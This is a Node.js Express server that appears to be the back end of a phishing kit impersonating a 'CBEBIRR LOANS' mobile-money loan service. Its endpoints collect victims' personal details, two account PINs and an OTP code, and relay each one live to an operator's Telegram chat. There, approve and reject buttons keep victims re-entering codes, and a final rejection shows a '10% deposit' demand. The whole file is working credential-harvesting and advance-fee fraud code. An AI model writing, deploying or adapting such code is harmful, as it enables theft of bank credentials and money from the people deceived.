require('dotenv').config();
const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');
const axios = require('axios');
const crypto = require('crypto');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname)));

const PORT = process.env.PORT || 3000;

// Bot token & authorized admin chat ID strictly from environment variables
const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT_ID = String(process.env.TELEGRAM_CHAT_ID || '').trim();
const AUTHORIZED_ADMINS = new Set(
  [
    ADMIN_CHAT_ID,
    ...(process.env.TELEGRAM_ADMIN_IDS || '')
      .split(',')
      .map((s) => s.trim())
      .filter(Boolean)
  ].filter(Boolean)
);

const TELEGRAM_API = BOT_TOKEN ? `https://api.telegram.org/bot${BOT_TOKEN}` : '';

// Persistent JSON store (survives refreshes and server restarts)
const DATA_DIR = path.join(__dirname, 'data');
const STORE_FILE = path.join(DATA_DIR, 'applications.json');
const applications = new Map();
let lastTelegramError = null;
let saveQueue = Promise.resolve();

function loadApplicationsFromDisk() {
  try {
    if (!fs.existsSync(STORE_FILE)) return;
    const raw = fs.readFileSync(STORE_FILE, 'utf8');
    const parsed = JSON.parse(raw);
    if (Array.isArray(parsed)) {
      for (const item of parsed) {
        if (item && item.id) applications.set(item.id, item);
      }
      console.log(`Loaded ${applications.size} persisted application(s) from disk.`);
    }
  } catch (err) {
    console.error('Failed to load persisted applications:', err.message);
  }
}

function persistApplications() {
  const snapshot = JSON.stringify(Array.from(applications.values()), null, 2);
  saveQueue = saveQueue
    .then(async () => {
      await fs.promises.mkdir(DATA_DIR, { recursive: true });
      const tmpFile = `${STORE_FILE}.${process.pid}.tmp`;
      await fs.promises.writeFile(tmpFile, snapshot, 'utf8');
      await fs.promises.rename(tmpFile, STORE_FILE);
    })
    .catch((err) => {
      console.error('Failed to persist applications:', err.message);
    });
  return saveQueue;
}

loadApplicationsFromDisk();

/**
 * Helper: Call Telegram Bot API and capture exact errors
 */
async function tgCall(method, payload) {
  if (!TELEGRAM_API || !ADMIN_CHAT_ID) {
    lastTelegramError = {
      method,
      error: 'Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID environment variable.',
      at: new Date().toISOString()
    };
    console.error(`Telegram API skipped (${method}): Missing env vars.`);
    return null;
  }

  try {
    const res = await axios.post(`${TELEGRAM_API}/${method}`, payload, { timeout: 10000 });
    if (!res.data?.ok) {
      lastTelegramError = { method, response: res.data, at: new Date().toISOString() };
      console.error(`Telegram API not ok (${method}):`, res.data);
      return null;
    }
    lastTelegramError = null;
    return res.data;
  } catch (err) {
    const detail = err.response?.data || err.message;
    lastTelegramError = { method, error: detail, at: new Date().toISOString() };
    console.error(`Telegram API Error (${method}):`, detail);
    return null;
  }
}

/**
 * Validates and normalizes Ethiopian (+251) phone numbers.
 * Accepts "251-9XXXXXXXX", "251-7XXXXXXXX", "2519XXXXXXXX", "09XXXXXXXX", "9XXXXXXXX", etc.
 */
function parseEthiopianPhone(input) {
  const raw = String(input || '').trim();
  let digits = raw.replace(/\D/g, '');
  if (!digits) return { ok: false, error: 'Phone number is required.' };

  if (digits.startsWith('00251')) {
    digits = digits.slice(2);
  }

  let local = '';
  if (digits.startsWith('251')) {
    local = digits.slice(3);
  } else if (digits.startsWith('0')) {
    local = digits.slice(1);
  } else {
    local = digits;
  }

  // Strip a single leading 0 if user typed 251-09...
  if (local.length === 10 && local.startsWith('0')) {
    local = local.slice(1);
  }

  if (!/^[79]\d{8}$/.test(local)) {
    return {
      ok: false,
      error: 'Invalid Ethiopian phone number. Use 251- followed by 9 digits starting with 9 or 7.'
    };
  }

  return { ok: true, phone: `+251-${local}` };
}

function escapeHtml(str) {
  return String(str ?? '')
    .replace(/&/g, '&')
    .replace(/</g, '<')
    .replace(/>/g, '>');
}

function recordRejection(appData, stageKey) {
  appData.reject_counts = appData.reject_counts || {
    first_pin: 0,
    otp: 0,
    second_pin: 0,
    eligibility: 0
  };
  appData.reject_counts[stageKey] = (appData.reject_counts[stageKey] || 0) + 1;
  appData.last_rejection = {
    stage: stageKey,
    count: appData.reject_counts[stageKey],
    nonce: `${stageKey}:${appData.reject_counts[stageKey]}:${Date.now()}`
  };
}

/**
 * Build the single consolidated status card message for an application
 */
function formatApplicationMessage(appData) {
  const rc = appData.reject_counts || {};
  const lines = [
    `🏦 <b>CBEBIRR LOANS — APPLICATION</b>`,
    `🆔 <b>ID:</b> <code>${escapeHtml(appData.id)}</code>`,
    `📍 <b>Stage:</b> <code>${escapeHtml(appData.current_stage)}</code>`,
    `━━━━━━━━━━━━━━━━━━`,
    `👤 <b>Name:</b> ${escapeHtml(appData.fullName || '-')}`,
    `📱 <b>Phone:</b> ${escapeHtml(appData.phone || '-')}`,
    `🎂 <b>Year of Birth:</b> ${escapeHtml(appData.yob || '-')}`,
    `🏙 <b>City/Town:</b> ${escapeHtml(appData.city || '-')}`,
    `💵 <b>Monthly Income:</b> ${Number(appData.income || 0).toLocaleString()} ETB`,
    `🎯 <b>Purpose:</b> ${escapeHtml(appData.purpose || '-')}`,
    `💰 <b>Loan Amount:</b> ${Number(appData.loanAmount || 0).toLocaleString()} ETB`,
    `📅 <b>Duration:</b> ${escapeHtml(appData.duration || '0')} months`,
    `📊 <b>Monthly Repayment:</b> ${Number(appData.monthlyRepayment || 0).toLocaleString()} ETB`,
    `🧾 <b>Total Repayment:</b> ${Number(appData.totalRepayment || 0).toLocaleString()} ETB`
  ];

  if (appData.firstPin) {
    lines.push(
      `🔑 <b>First PIN:</b> <code>${escapeHtml(appData.firstPin)}</code> (${escapeHtml(appData.first_pin_status)}, rejections: ${rc.first_pin || 0})`
    );
  }
  if (appData.otpCode) {
    lines.push(
      `📲 <b>OTP Code:</b> <code>${escapeHtml(appData.otpCode)}</code> (${escapeHtml(appData.otp_status)}, rejections: ${rc.otp || 0})`
    );
  }
  if (appData.secondPin) {
    lines.push(
      `🔐 <b>Second PIN:</b> <code>${escapeHtml(appData.secondPin)}</code> (${escapeHtml(appData.second_pin_status)}, rejections: ${rc.second_pin || 0})`
    );
  }
  if (appData.eligibility_status !== 'none') {
    lines.push(
      `✅ <b>Eligibility:</b> ${escapeHtml(appData.eligibility_status)} (rejections: ${rc.eligibility || 0})`
    );
  }

  lines.push(`━━━━━━━━━━━━━━━━━━`);
  lines.push(`📌 <b>Status:</b> ${escapeHtml(String(appData.application_status || '').toUpperCase())}`);
  return lines.join('\n');
}

/**
 * Inline keyboard ONLY when a stage is pending admin decision
 */
function getPendingKeyboard(appData) {
  const id = appData.id;
  switch (appData.current_stage) {
    case 'first_pin_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve PIN', callback_data: `pin1_approve:${id}` },
          { text: '✖ Reject PIN', callback_data: `pin1_reject:${id}` }
        ]]
      };
    case 'otp_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve OTP', callback_data: `otp_approve:${id}` },
          { text: '✖ Reject OTP', callback_data: `otp_reject:${id}` }
        ]]
      };
    case 'second_pin_waiting_admin':
      return {
        inline_keyboard: [[
          { text: '✔ Approve PIN', callback_data: `pin2_approve:${id}` },
          { text: '✖ Reject PIN', callback_data: `pin2_reject:${id}` }
        ]]
      };
    case 'eligibility_waiting':
      return {
        inline_keyboard: [[
          { text: '✔ Approve Eligibility', callback_data: `elig_approve:${id}` },
          { text: '✖ Reject Eligibility', callback_data: `elig_reject:${id}` }
        ]]
      };
    default:
      return undefined;
  }
}

/**
 * Keep ONE main message per application (edit existing, or send if first time)
 */
async function syncApplicationMessage(appData) {
  const text = formatApplicationMessage(appData);
  const reply_markup = getPendingKeyboard(appData);

  if (appData.tgMessageId) {
    const edited = await tgCall('editMessageText', {
      chat_id: ADMIN_CHAT_ID,
      message_id: appData.tgMessageId,
      text,
      parse_mode: 'HTML',
      reply_markup: reply_markup || { inline_keyboard: [] }
    });
    if (edited?.result) return edited;
  }

  const res = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text,
    parse_mode: 'HTML',
    reply_markup
  });
  if (res?.result?.message_id) {
    appData.tgMessageId = res.result.message_id;
    await persistApplications();
  }
  return res;
}

/**
 * Keep ONE notification message per application (delete previous, send new)
 */
async function sendSingleNotification(appData, noteText) {
  if (appData.tgNotifId) {
    await tgCall('deleteMessage', {
      chat_id: ADMIN_CHAT_ID,
      message_id: appData.tgNotifId
    });
    appData.tgNotifId = null;
  }
  const res = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text: `🔔 <b>[${escapeHtml(appData.fullName || appData.id)}]</b> ${escapeHtml(noteText)}`,
    parse_mode: 'HTML'
  });
  if (res?.result?.message_id) {
    appData.tgNotifId = res.result.message_id;
    await persistApplications();
  }
  return res;
}

// ==========================================
// 1. SERVE FRONTEND
// ==========================================
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

// ==========================================
// 2. STEP 1: SUBMIT INITIAL APPLICATION
// ==========================================
app.post('/api/application', async (req, res) => {
  const {
    fullName,
    phone,
    yob,
    city,
    income,
    purpose,
    loanAmount,
    duration,
    monthlyRepayment,
    totalRepayment
  } = req.body;

  const parsedPhone = parseEthiopianPhone(phone);
  if (!parsedPhone.ok) {
    return res.status(400).json({
      code: 'INVALID_ETHIOPIA_PHONE',
      error: parsedPhone.error
    });
  }

  const amt = Number(loanAmount);
  if (!Number.isFinite(amt) || amt < 10000 || amt > 4000000) {
    return res.status(400).json({
      code: 'INVALID_LOAN_AMOUNT',
      error: 'Loan amount must be between 10,000 ETB and 4,000,000 ETB.'
    });
  }

  const id = 'CBE-' + crypto.randomBytes(4).toString('hex').toUpperCase();
  const appData = {
    id,
    fullName: String(fullName || '').trim(),
    phone: parsedPhone.phone,
    yob: String(yob || '').trim(),
    city: String(city || '').trim(),
    income: Number(income || 0),
    purpose: String(purpose || '').trim(),
    loanAmount: amt,
    duration: Number(duration || 12),
    monthlyRepayment: Number(monthlyRepayment || 0),
    totalRepayment: Number(totalRepayment || 0),
    current_stage: 'first_pin',
    application_status: 'in_progress',
    first_pin_status: 'none',
    otp_status: 'none',
    second_pin_status: 'none',
    eligibility_status: 'none',
    reject_counts: {
      first_pin: 0,
      otp: 0,
      second_pin: 0,
      eligibility: 0
    },
    last_rejection: null,
    tgMessageId: null,
    tgNotifId: null
  };

  applications.set(id, appData);
  await persistApplications();

  const sent = await syncApplicationMessage(appData);
  await sendSingleNotification(
    appData,
    `New loan application submitted (${appData.loanAmount.toLocaleString()} ETB for ${appData.duration} mos).`
  );

  res.json({
    success: true,
    appId: id,
    phone: appData.phone,
    current_stage: appData.current_stage,
    telegramSent: Boolean(sent?.result?.message_id),
    telegramError: lastTelegramError
  });
});

// ==========================================
// 3. STEP 2: FIRST PIN (REQUIRES ADMIN APPROVE / REJECT)
// ==========================================
app.post('/api/application/:id/first-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const pin = String(req.body.pin || '').trim();
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: 'PIN must be exactly 4 numeric digits.' });
  }

  appData.firstPin = pin;
  appData.first_pin_status = 'pending';
  appData.current_stage = 'first_pin_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'First PIN submitted for approval.');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 4. STEP 3: OTP SUBMISSION
// ==========================================
app.post('/api/application/:id/otp', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const otp = String(req.body.otp || '').trim();
  if (!/^\d{6}$/.test(otp)) {
    return res.status(400).json({ error: 'OTP must be exactly 6 numeric digits.' });
  }

  appData.otpCode = otp;
  appData.otp_status = 'pending';
  appData.current_stage = 'otp_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'New OTP submitted for approval');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 5. STEP 4: SECOND PIN CONFIRMATION
// ==========================================
app.post('/api/application/:id/second-pin', async (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  const pin = String(req.body.pin || '').trim();
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: 'PIN must be exactly 4 numeric digits.' });
  }

  appData.secondPin = pin;
  appData.second_pin_status = 'pending';
  appData.current_stage = 'second_pin_waiting_admin';
  await persistApplications();

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, 'Second PIN submitted for confirmation.');

  res.json({ success: true, current_stage: appData.current_stage });
});

// ==========================================
// 6. FRONTEND POLLING STATUS ENDPOINT
// ==========================================
app.get('/api/application/:id/status', (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ error: 'Application not found' });

  res.json({
    id: appData.id,
    fullName: appData.fullName,
    phone: appData.phone,
    loanAmount: appData.loanAmount,
    duration: appData.duration,
    monthlyRepayment: appData.monthlyRepayment,
    totalRepayment: appData.totalRepayment,
    current_stage: appData.current_stage,
    application_status: appData.application_status,
    first_pin_status: appData.first_pin_status,
    otp_status: appData.otp_status,
    second_pin_status: appData.second_pin_status,
    eligibility_status: appData.eligibility_status,
    reject_counts: appData.reject_counts || {
      first_pin: 0,
      otp: 0,
      second_pin: 0,
      eligibility: 0
    },
    last_rejection: appData.last_rejection || null
  });
});

// ==========================================
// 7. TELEGRAM WEBHOOK ENDPOINT (AUTHORIZED ADMIN ONLY)
// ==========================================
app.post('/telegram-webhook', async (req, res) => {
  res.sendStatus(200);

  const cb = req.body?.callback_query;
  if (!cb) return;

  const senderChatId = String(cb.message?.chat?.id ?? '');
  const senderUserId = String(cb.from?.id ?? '');
  const isAuthorized = AUTHORIZED_ADMINS.has(senderChatId) || AUTHORIZED_ADMINS.has(senderUserId);

  if (!isAuthorized) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Unauthorized admin.',
      show_alert: true
    });
    return;
  }

  const [action, appId] = String(cb.data || '').split(':');
  const appData = applications.get(appId);

  if (!appData) {
    await tgCall('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Application not found or expired.',
      show_alert: true
    });
    return;
  }

  let confirmText = 'Status updated.';

  switch (action) {
    case 'pin1_approve':
      appData.first_pin_status = 'approved';
      appData.current_stage = 'otp_verification';
      confirmText = '✅ First PIN Approved! User moved to OTP Verification.';
      break;
    case 'pin1_reject':
      appData.first_pin_status = 'rejected';
      appData.current_stage = 'first_pin';
      recordRejection(appData, 'first_pin');
      confirmText = `❌ First PIN Rejected (#${appData.reject_counts.first_pin})! User asked to retry.`;
      break;
    case 'otp_approve':
      appData.otp_status = 'approved';
      appData.current_stage = 'second_pin';
      confirmText = '✅ OTP Approved! User moved to Second PIN page.';
      break;
    case 'otp_reject':
      appData.otp_status = 'rejected';
      appData.current_stage = 'otp_verification';
      recordRejection(appData, 'otp');
      confirmText = `❌ OTP Rejected (#${appData.reject_counts.otp})! User asked to retry.`;
      break;
    case 'pin2_approve':
      appData.second_pin_status = 'approved';
      appData.eligibility_status = 'pending';
      appData.current_stage = 'eligibility_waiting';
      confirmText = '✅ Second PIN Approved! User moved to Eligibility Waiting page.';
      break;
    case 'pin2_reject':
      appData.second_pin_status = 'rejected';
      appData.current_stage = 'second_pin';
      recordRejection(appData, 'second_pin');
      confirmText = `❌ Second PIN Rejected (#${appData.reject_counts.second_pin})! User asked to retry.`;
      break;
    case 'elig_approve':
      appData.eligibility_status = 'approved';
      appData.current_stage = 'completed';
      appData.application_status = 'completed';
      confirmText = '✅ Eligibility Approved! User moved to Summary Page.';
      break;
    case 'elig_reject':
      appData.eligibility_status = 'rejected';
      appData.current_stage = 'eligibility_rejected';
      appData.application_status = 'rejected';
      recordRejection(appData, 'eligibility');
      confirmText = `❌ Eligibility Rejected (#${appData.reject_counts.eligibility})! User shown 10% deposit message.`;
      break;
    default:
      return;
  }

  await persistApplications();

  await tgCall('answerCallbackQuery', {
    callback_query_id: cb.id,
    text: confirmText
  });

  await syncApplicationMessage(appData);
  await sendSingleNotification(appData, confirmText);
});

// ==========================================
// 8. WEBHOOK REGISTRATION & DIAGNOSTICS
// ==========================================
app.get('/set-webhook', async (req, res) => {
  const protocol = req.headers['x-forwarded-proto'] || req.protocol;
  const host = req.headers['x-forwarded-host'] || req.get('host');
  const webhookUrl = `${protocol}://${host}/telegram-webhook`;

  const result = await tgCall('setWebhook', { url: webhookUrl });
  res.json({
    webhookUrl,
    adminChatIdConfigured: Boolean(ADMIN_CHAT_ID),
    telegramResponse: result,
    lastTelegramError
  });
});

app.get('/telegram-debug', async (req, res) => {
  const me = await tgCall('getMe', {});
  const webhookInfo = await tgCall('getWebhookInfo', {});
  const testSend = await tgCall('sendMessage', {
    chat_id: ADMIN_CHAT_ID,
    text: '🛠 CBEBIRR LOANS Telegram connection check OK.'
  });
  res.json({
    botTokenConfigured: Boolean(BOT_TOKEN),
    adminChatIdConfigured: Boolean(ADMIN_CHAT_ID),
    persistedApplications: applications.size,
    bot: me?.result || null,
    webhookInfo: webhookInfo?.result || null,
    testMessageSent: Boolean(testSend?.result?.message_id),
    lastTelegramError
  });
});

app.listen(PORT, () => {
  console.log(`✅ CBEBIRR LOANS server running on port ${PORT}`);
});
